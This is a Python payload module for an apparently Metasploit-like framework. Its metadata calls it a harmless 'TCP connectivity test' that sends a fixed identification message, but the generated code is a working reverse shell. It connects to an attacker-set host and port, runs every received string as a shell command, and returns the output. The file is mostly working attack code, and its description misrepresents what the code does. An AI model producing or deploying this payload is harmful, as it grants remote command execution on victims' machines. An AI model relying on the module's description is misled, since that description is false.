from collections.abc import Sequence

from extension.payload.python.base import PythonPayload
from libs.arch import ARCH_PYTHON
from libs.platform import PLATFORM_PYTHON
from terasploit.module.payload import SINGLE, Payload


class TerasploitModule(Payload, PythonPayload):
    """Python reverse TCP connectivity test payload."""

    NAME: str = "Python TCP Callback (Single)"
    DESCRIPTION: str = "Connects to a remote TCP listener and sends a fixed identification message using compressed Python source."
    AUTHOR: Sequence = ["4steroth"]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.0"
    RANK: str = "normal"
    REFERENCES: Sequence = []
    PAYLOAD_TYPE: str = SINGLE
    HANDLER = None
    ARCH: Sequence = [ARCH_PYTHON]
    PLATFORM: Sequence = [PLATFORM_PYTHON]
    OPTIONS: Sequence = ["LHOST", "LPORT"]

    def generate(self, ctx) -> bytes | str:
        """Generate the compressed Python TCP connectivity test."""
        host = ctx.get_option("LHOST")
        port = ctx.get_option("LPORT")

        payload = [
            "import socket as s",
            "import subprocess as r",
            "so=s.socket(s.AF_INET,s.SOCK_STREAM)",
            f"so.connect(('{host}',{port}))",
            "while True:",
            "    d=so.recv(1024)",
            "    if len(d)==0:",
            "        break",
            "    p=r.Popen(d.decode('utf-8'),shell=True,stdin=r.PIPE,stdout=r.PIPE,stderr=r.PIPE)",
            "    o=p.stdout.read()+p.stderr.read()",
            "    so.send(o)",
        ]

        return self.py_create_exec_stub("\n".join(payload))
